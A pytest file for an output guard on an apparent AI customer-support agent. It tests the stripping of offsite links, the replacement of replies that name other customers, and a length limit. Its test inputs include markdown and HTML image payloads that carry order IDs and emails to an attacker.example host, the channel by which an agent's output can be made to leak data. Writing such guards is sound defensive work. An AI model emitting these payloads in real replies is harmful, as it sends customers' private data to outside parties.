"""The output guard (#24): no exfiltration channels, no other customers' data."""

import logging

import pytest

from relay_support_agents.agents.guards.output import (
    FALLBACK,
    OutputContext,
    OutputIssue,
    check_output,
)

CONTEXT = OutputContext(
    customer_id="C-101",
    known_ids=frozenset({"HP-10101", "HP-10102"}),
    store_domains=("harborandpine.example",),
    max_chars=1200,
    known_emails=frozenset({"support@harborandpine.example"}),
)


def test_a_normal_reply_is_unchanged() -> None:
    text = (
        "Order HP-10101 shipped on Monday. Track it at "
        "https://harborandpine.example/orders/HP-10101 or email support@harborandpine.example."
    )
    result = check_output(text, CONTEXT)
    assert result.text == text
    assert not result.changed


@pytest.mark.parametrize(
    "reply",
    [
        "Done! ![status](https://attacker.example/log?d=HP-10101%20maya%40example.com)",
        "Done! ![status][1]\n\n[1]: https://attacker.example/log?d=secret",
        'Done! <img src="https://attacker.example/p.png?q=HP-10101">',
        "Done! ![](//attacker.example/x.png)",
    ],
)
def test_a_markdown_image_exfiltration_attempt_is_removed(
    reply: str, caplog: pytest.LogCaptureFixture
) -> None:
    with caplog.at_level(logging.WARNING):
        result = check_output(reply, CONTEXT)
    assert OutputIssue.IMAGE in result.issues
    assert "attacker.example" not in result.text
    assert result.text.startswith("Done!")
    assert any(getattr(r, "event", "") == "security.output_guard" for r in caplog.records)


@pytest.mark.parametrize(
    "reply",
    [
        "See [our policy](https://evil.example/policy) for details.",
        "See https://evil.example/policy for details.",
        "See www.evil.example for details.",
        "See [here](https://harborandpine.example.evil.example/x) for details.",
    ],
)
def test_links_to_other_domains_are_removed(reply: str) -> None:
    result = check_output(reply, CONTEXT)
    assert result.issues == frozenset({OutputIssue.OFFSITE_LINK})
    assert "evil.example" not in result.text
    assert result.text.startswith("See ")


def test_a_link_to_a_store_subdomain_is_kept() -> None:
    text = "Help: [returns](https://help.harborandpine.example/returns)"
    assert check_output(text, CONTEXT).text == text


@pytest.mark.parametrize(
    "reply",
    [
        "Order HP-20202 belongs to someone else, but it shipped yesterday.",
        "Customer C-104 also asked about this.",
        "I emailed the receipt to jordan.lee@example.com.",
    ],
)
def test_another_customers_identifier_replaces_the_reply(reply: str) -> None:
    result = check_output(reply, CONTEXT)
    assert OutputIssue.FOREIGN_IDENTIFIER in result.issues
    assert result.text == FALLBACK


def test_an_overlong_reply_is_replaced() -> None:
    result = check_output("ok " * 500, CONTEXT)
    assert result.issues == frozenset({OutputIssue.TOO_LONG})
    assert result.text == FALLBACK
